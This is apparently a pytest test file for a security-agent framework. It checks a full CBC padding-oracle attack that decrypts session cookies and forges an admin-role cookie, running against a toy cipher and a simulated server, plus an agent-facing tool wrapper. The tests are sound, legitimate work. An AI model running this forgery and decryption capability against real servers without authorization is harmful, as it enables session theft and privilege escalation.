"""secai/oracles.py: the full Vaudenay CBC padding-oracle attack (`padding_oracle`'s opt-in `full_decrypt` /
`forge_plaintext`) - recovering every block's real plaintext, or forging a brand-new valid ciphertext, using
only the same valid/invalid padding signal the existing single-byte confirm step already establishes, never a
key. Tested against a toy, INSECURE keyed XOR "block cipher" standing in for a real one: the attack is a
black-box structural attack on CBC/PKCS7 (it never reads or needs the real cipher), so any keyed bijection
proves the ATTACK's own logic is correct - secai implements no AES and needs none to prove this code is right.
"""

import base64
import hashlib
import os

import pytest

from secai.oracles import (Resp, _BudgetExhausted, _pkcs7_pad, _pkcs7_strip, _vaudenay_decrypt,
                           _vaudenay_decrypt_block, _vaudenay_forge, padding_oracle)

BLOCK = 16


def _toy_cipher(key: bytes, block_size: int = BLOCK):
    """A keyed, self-inverse permutation (XOR with a key-derived mask) - serves as both "E_k" and "D_k" for
    this toy CBC, since the attack never calls it directly; only the simulated server does."""
    mask = hashlib.sha256(key).digest()[:block_size]

    def d(block: bytes) -> bytes:
        return bytes(a ^ b for a, b in zip(block, mask))
    return d


def _cbc_encrypt(d, plaintext_padded: bytes, block_size: int = BLOCK, iv: bytes | None = None) -> bytes:
    iv = iv or os.urandom(block_size)
    prev, out = iv, [iv]
    for i in range(0, len(plaintext_padded), block_size):
        p = plaintext_padded[i:i + block_size]
        c = d(bytes(a ^ b for a, b in zip(p, prev)))     # self-inverse toy cipher: E_k == D_k == d
        out.append(c)
        prev = c
    return b"".join(out)


def _cbc_decrypt(d, raw: bytes, block_size: int = BLOCK) -> bytes:
    blocks = [raw[i:i + block_size] for i in range(0, len(raw), block_size)]
    out = []
    for i in range(1, len(blocks)):
        out.append(bytes(a ^ b for a, b in zip(d(blocks[i]), blocks[i - 1])))
    return b"".join(out)


def _toy_server_send(d, block_size: int = BLOCK):
    """Simulates a vulnerable server: decrypts whatever ciphertext it is handed and answers differently
    depending on whether the LAST block's padding is valid - the one behavior the whole attack needs."""
    def send(cookie_b64: str) -> Resp:
        try:
            raw = base64.b64decode(cookie_b64, validate=True)
        except Exception:
            return Resp(400, "bad base64")
        if len(raw) < 2 * block_size or len(raw) % block_size:
            return Resp(400, "bad length")
        pt = _cbc_decrypt(d, raw, block_size)
        return Resp(200, "padding ok") if _pkcs7_strip(pt, block_size) is not None else Resp(400, "padding error")
    return send


# --------------------------------------------------------------------------
# PKCS7
# --------------------------------------------------------------------------

@pytest.mark.parametrize("length", [0, 1, 15, 16, 17, 31, 32])
def test_pkcs7_pad_and_strip_round_trip(length):
    data = bytes(range(length % 256)) if length else b""
    data = os.urandom(length)
    padded = _pkcs7_pad(data, BLOCK)
    assert len(padded) % BLOCK == 0 and len(padded) >= BLOCK
    assert _pkcs7_strip(padded, BLOCK) == data


def test_pkcs7_strip_rejects_garbage_padding():
    assert _pkcs7_strip(b"a" * 16, BLOCK) is None                       # last byte 'a' = 0x61, way over block_size
    assert _pkcs7_strip(b"x" * 15 + b"\x00", BLOCK) is None             # pad_len 0 is never valid
    assert _pkcs7_strip(b"x" * 14 + b"\x03\x02", BLOCK) is None         # inconsistent padding bytes
    assert _pkcs7_strip(b"", BLOCK) is None
    assert _pkcs7_strip(b"x" * 10, BLOCK) is None                       # not a block_size multiple


# --------------------------------------------------------------------------
# The attack primitive, in isolation (no padding_oracle(), no TargetHTTP)
# --------------------------------------------------------------------------

def test_vaudenay_decrypt_block_recovers_the_real_intermediate_value():
    d = _toy_cipher(b"test-key-1")
    plaintext = _pkcs7_pad(b"hello block", BLOCK)
    raw = _cbc_encrypt(d, plaintext, BLOCK)
    iv, c1 = raw[:BLOCK], raw[BLOCK:2 * BLOCK]
    send = _toy_server_send(d)

    def oracle(prev_candidate: bytes) -> bool:
        return send(base64.b64encode(prev_candidate + c1).decode()).status == 200
    budget = [100000]
    intermediate = _vaudenay_decrypt_block(oracle, BLOCK, budget)
    recovered_plaintext = bytes(a ^ b for a, b in zip(intermediate, iv))
    assert recovered_plaintext == plaintext[:BLOCK]
    assert budget[0] < 100000           # it actually spent some of the budget


def test_vaudenay_decrypt_recovers_every_block_of_a_multi_block_message():
    d = _toy_cipher(b"test-key-2")
    plaintext = _pkcs7_pad(b"a secret value that spans more than one whole AES block of plaintext", BLOCK)
    assert len(plaintext) > 2 * BLOCK          # make sure this really exercises multiple blocks
    raw = _cbc_encrypt(d, plaintext, BLOCK)
    send = _toy_server_send(d)

    def oracle_for(target: bytes):
        def classify(prev_candidate: bytes) -> bool:
            return send(base64.b64encode(prev_candidate + target).decode()).status == 200
        return classify
    budget = [10**7]
    per_block, complete = _vaudenay_decrypt(oracle_for, raw, BLOCK, budget)
    assert complete and all(b is not None for b in per_block)
    assert b"".join(per_block) == plaintext
    assert _pkcs7_strip(b"".join(per_block), BLOCK) == b"a secret value that spans more than one whole AES block of plaintext"


def test_vaudenay_decrypt_under_budget_returns_a_clean_trailing_suffix_not_a_guess():
    d = _toy_cipher(b"test-key-3")
    plaintext = _pkcs7_pad(b"X" * (3 * BLOCK - 5), BLOCK)     # 3 ciphertext blocks to recover
    raw = _cbc_encrypt(d, plaintext, BLOCK)
    send = _toy_server_send(d)

    def oracle_for(target: bytes):
        def classify(prev_candidate: bytes) -> bool:
            return send(base64.b64encode(prev_candidate + target).decode()).status == 200
        return classify
    # enough budget for roughly one full block (worst case 256*16=4096; average far less) but not three
    budget = [4096]
    per_block, complete = _vaudenay_decrypt(oracle_for, raw, BLOCK, budget)
    assert not complete
    # None can only ever be a PREFIX of the list (recovery runs from the end backward)
    none_positions = [i for i, b in enumerate(per_block) if b is None]
    real_positions = [i for i, b in enumerate(per_block) if b is not None]
    assert none_positions == list(range(len(none_positions)))       # a contiguous prefix, nothing after it
    assert real_positions == list(range(len(none_positions), len(per_block)))
    assert real_positions        # at least the last block was recovered
    for i in real_positions:
        assert per_block[i] == plaintext[i * BLOCK:(i + 1) * BLOCK]      # whatever IS present must be exactly right


def test_vaudenay_forge_raises_budget_exhausted_rather_than_a_wrong_partial_value():
    d = _toy_cipher(b"test-key-4")
    send = _toy_server_send(d)

    def oracle_for(target: bytes):
        def classify(prev_candidate: bytes) -> bool:
            return send(base64.b64encode(prev_candidate + target).decode()).status == 200
        return classify
    with pytest.raises(_BudgetExhausted):
        _vaudenay_forge(oracle_for, _pkcs7_pad(b"role=admin" * 3, BLOCK), BLOCK, [50], os.urandom)


def test_vaudenay_forge_produces_a_ciphertext_that_really_decrypts_to_chosen_plaintext_under_the_real_cipher():
    d = _toy_cipher(b"test-key-5")
    send = _toy_server_send(d)

    def oracle_for(target: bytes):
        def classify(prev_candidate: bytes) -> bool:
            return send(base64.b64encode(prev_candidate + target).decode()).status == 200
        return classify
    chosen = b'{"role":"admin"}'
    forged = _vaudenay_forge(oracle_for, _pkcs7_pad(chosen, BLOCK), BLOCK, [10**7], os.urandom)
    # white-box: decrypting it with the SAME (never-touched-by-the-attack) cipher recovers exactly the chosen plaintext
    assert _pkcs7_strip(_cbc_decrypt(d, forged, BLOCK), BLOCK) == chosen
    # black-box: the simulated server itself (which never sees the key either) accepts it as validly padded
    assert send(base64.b64encode(forged).decode()).status == 200


# --------------------------------------------------------------------------
# Through padding_oracle() itself (the oracle an agent actually calls)
# --------------------------------------------------------------------------

def test_padding_oracle_full_decrypt_recovers_the_real_plaintext_end_to_end():
    d = _toy_cipher(b"test-key-6")
    secret_plaintext = b'{"user":"alice","role":"customer"}'
    raw = _cbc_encrypt(d, _pkcs7_pad(secret_plaintext, BLOCK), BLOCK)
    cookie = base64.b64encode(raw).decode()
    send = _toy_server_send(d)
    result = padding_oracle(send, cookie, block_size=BLOCK, tries=255, full_decrypt=True, max_oracle_requests=10**7)
    assert result.verdict == "confirmed"
    assert result.artifact["decrypt_complete"] is True
    assert result.artifact["decrypted"] == secret_plaintext.decode()


def test_padding_oracle_full_decrypt_budget_cutoff_is_honest_not_silent():
    d = _toy_cipher(b"test-key-7")
    raw = _cbc_encrypt(d, _pkcs7_pad(b"Y" * (3 * BLOCK), BLOCK), BLOCK)
    cookie = base64.b64encode(raw).decode()
    send = _toy_server_send(d)
    result = padding_oracle(send, cookie, block_size=BLOCK, tries=255, full_decrypt=True, max_oracle_requests=4096)
    assert result.verdict == "confirmed"           # the single-byte confirm step itself is unaffected
    assert result.artifact["decrypt_complete"] is False
    assert "decrypted_partial_hex" in result.artifact and "budget exhausted" in result.artifact["decrypt_note"]
    assert "decrypted" not in result.artifact       # never a full plaintext claim when it is not actually complete


def test_padding_oracle_forge_plaintext_end_to_end_mints_a_working_new_cookie():
    d = _toy_cipher(b"test-key-8")
    # exactly 48 bytes (a block_size multiple) so PKCS7 adds a full extra pad block (pad_len=16, never the
    # pad_len=1 case): with pad_len=1 there is NO single-byte tamper that keeps padding valid (flipping the
    # one pad byte away from 0x01 can never coincidentally look like pad_len=1 again), so the single-byte
    # confirm step this test depends on - unrelated to this feature, already shipped - cannot see a split at
    # all; this is a real, deterministic property of that message shape, not something to make tries=255 against.
    raw = _cbc_encrypt(d, _pkcs7_pad(b"anything, just needs to be a real issued cookie!", BLOCK), BLOCK)
    cookie = base64.b64encode(raw).decode()
    send = _toy_server_send(d)
    # tries=255 (every non-zero single-byte mask) makes the confirm step itself deterministic here: the default
    # tries=64 is a bounded SAMPLE (see padding_oracle's own docstring) and can, by chance, miss the one-in-256
    # valid-padding byte on an unlucky random cookie - a pre-existing, documented property of the confirm step
    # this test must not be flaky against, not something this feature changes.
    result = padding_oracle(send, cookie, block_size=BLOCK, tries=255, forge_plaintext=b'{"role":"admin"}', max_oracle_requests=10**7)
    assert result.verdict == "confirmed"
    forged_b64 = result.artifact["forged_value"]
    forged_raw = base64.b64decode(forged_b64)
    assert _pkcs7_strip(_cbc_decrypt(d, forged_raw, BLOCK), BLOCK) == b'{"role":"admin"}'
    assert send(forged_b64).status == 200


# --------------------------------------------------------------------------
# Through oracle_tool/run_oracle - the shape an agent actually calls
# --------------------------------------------------------------------------

def test_oracle_tool_wires_padding_oracle_full_decrypt_and_forge_end_to_end(tmp_path):
    import json as _json

    from secai.agent import TargetHTTP
    from secai.oracles import oracle_tool
    d = _toy_cipher(b"test-key-oracle-tool")
    secret = b'{"user":"alice","role":"customer"}'
    cookie_value = base64.b64encode(_cbc_encrypt(d, _pkcs7_pad(secret, BLOCK), BLOCK)).decode()

    def transport(req):
        cookie_hdr = next((v for k, v in req["headers"].items() if k.lower() == "cookie"), "")
        sess = dict(p.split("=", 1) for p in cookie_hdr.split("; ") if "=" in p).get("sess", "")
        try:
            raw = base64.b64decode(sess, validate=True)
            ok = _pkcs7_strip(_cbc_decrypt(d, raw, BLOCK), BLOCK) is not None
        except Exception:
            ok = False
        return {"status": 200 if ok else 400, "headers": [], "body": "padding ok" if ok else "padding error"}
    http = TargetHTTP(transport, {}, budget=10**6, log_path=tmp_path / "r.log")
    tool = oracle_tool(http)
    out = _json.loads(tool.handler({
        "kind": "padding_oracle", "path": "/whoami", "cookie_name": "sess", "cookie_value": cookie_value,
        "block_size": BLOCK, "tries": 255, "full_decrypt": True, "max_oracle_requests": "20000",
    }).split("\n", 1)[1].rsplit("\n", 1)[0])
    assert out["verdict"] == "confirmed"
    assert out["artifact"]["decrypt_complete"] is True
    assert out["artifact"]["decrypted"] == secret.decode()

    out2 = _json.loads(tool.handler({
        "kind": "padding_oracle", "path": "/whoami", "cookie_name": "sess", "cookie_value": cookie_value,
        "block_size": BLOCK, "tries": 255, "forge_plaintext": '{"role":"admin"}', "max_oracle_requests": "20000",
    }).split("\n", 1)[1].rsplit("\n", 1)[0])
    assert out2["verdict"] == "confirmed"
    forged_raw = base64.b64decode(out2["artifact"]["forged_value"])
    assert _pkcs7_strip(_cbc_decrypt(d, forged_raw, BLOCK), BLOCK) == b'{"role":"admin"}'


def test_oracle_tool_rejects_a_non_string_forge_plaintext(tmp_path):
    from secai.agent import TargetHTTP
    from secai.oracles import oracle_tool
    http = TargetHTTP(lambda req: {"status": 200, "headers": [], "body": "x"}, {}, budget=10, log_path=tmp_path / "r.log")
    with pytest.raises(ValueError, match="forge_plaintext must be a string"):
        oracle_tool(http).handler({"kind": "padding_oracle", "path": "/x", "cookie_name": "sess",
                                   "cookie_value": "x", "forge_plaintext": 123})


def test_padding_oracle_without_full_decrypt_or_forge_keeps_the_old_empty_artifact():
    """Unchanged default behaviour: a plain confirm (no new opt-in params) still returns artifact == {},
    exactly as before this feature existed - existing callers see nothing different."""
    d = _toy_cipher(b"test-key-9")
    raw = _cbc_encrypt(d, _pkcs7_pad(b"unchanged", BLOCK), BLOCK)
    cookie = base64.b64encode(raw).decode()
    result = padding_oracle(_toy_server_send(d), cookie, block_size=BLOCK)
    assert result.verdict == "confirmed" and result.artifact == {}
